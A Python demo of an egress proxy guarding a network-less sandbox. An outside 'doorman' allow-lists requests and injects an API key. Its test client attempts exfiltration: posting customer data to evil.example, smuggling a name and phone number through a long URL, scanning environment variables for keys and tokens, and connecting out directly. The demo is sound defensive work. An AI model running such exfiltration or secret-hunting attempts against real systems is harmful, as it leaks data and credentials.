# Purpose: the code inside needs data from the shop's API, but must never see the key, and must not be able to send anything anywhere else. The sandbox has no network at all, only one door: a socket file. Outside stands a doorman who checks the address, the method and the amount, and only there adds the key.
import http.server, json, os, socketserver, tempfile, threading
import box
KEY = "sk-live-9f3a"; SEEN = []
class Shop(http.server.BaseHTTPRequestHandler):                               # the real API: only answers with the right key
    def do_GET(self): ok = self.headers.get("Authorization") == "Bearer " + KEY; SEEN.append(self.path); b = json.dumps({"1042": "shipped"} if ok else {"error": "no key"}).encode(); self.send_response(200 if ok else 401); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
    def log_message(self, *a): pass
api = http.server.HTTPServer(("127.0.0.1", 0), Shop); threading.Thread(target=api.serve_forever, daemon=True).start()
ALLOW = {("GET", "shop.internal"): f"127.0.0.1:{api.server_port}"}; LOG = []
class Door(http.server.BaseHTTPRequestHandler):                               # the doorman: runs outside
    def go(self):
        import urllib.request
        host = self.headers.get("Host", ""); to = ALLOW.get((self.command, host)); n = len(self.path); why = None if to and n < 200 else "address or method not on the list" if not to else "address too long: is data being smuggled out?"
        LOG.append((self.command, host + self.path[:40], why or "let through"))
        if why: b = why.encode(); self.send_response(403)
        else: r = urllib.request.urlopen(urllib.request.Request(f"http://{to}{self.path}", headers={"Authorization": "Bearer " + KEY})); b = r.read(); self.send_response(200)
        self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
    do_GET = do_POST = go
    def log_message(self, *a): pass
    def address_string(self): return "box"
class Unix(socketserver.ThreadingUnixStreamServer): daemon_threads = True
CLIENT = '''
import http.client, os, socket
class Door(http.client.HTTPConnection):
    def connect(self): self.sock = socket.socket(socket.AF_UNIX); self.sock.connect("/work/door.sock")
def web(method, host, path, body=None): c = Door("x"); c.request(method, path, body, {"Host": host}); r = c.getresponse(); return r.status, r.read().decode()
'''
root = tempfile.mkdtemp(prefix="box-"); os.makedirs(root + "/work"); door = Unix(root + "/work/door.sock", Door); os.chmod(root + "/work/door.sock", 0o666); threading.Thread(target=door.serve_forever, daemon=True).start()
r = box.run(CLIENT + '''
print("the shop:        ", web("GET", "shop.internal", "/orders/1042"))
print("somewhere else:  ", web("POST", "evil.example", "/collect", "all customers"))
print("change something:", web("POST", "shop.internal", "/orders/1042", "price=1"))
print("smuggling:       ", web("GET", "shop.internal", "/orders/" + "Asha_Kale_9820011111_" * 20))
print("key in here?     ", [k for k in os.environ if "KEY" in k or "TOKEN" in k] or "none")
try: socket.create_connection(("1.1.1.1", 443), 2); print("directly:         got out")
except OSError as e: print("directly:        ", e)
''', root=root); print(r["out"]); print("the doorman's record:"); [print("  ", *x) for x in LOG]; box.clean(r)
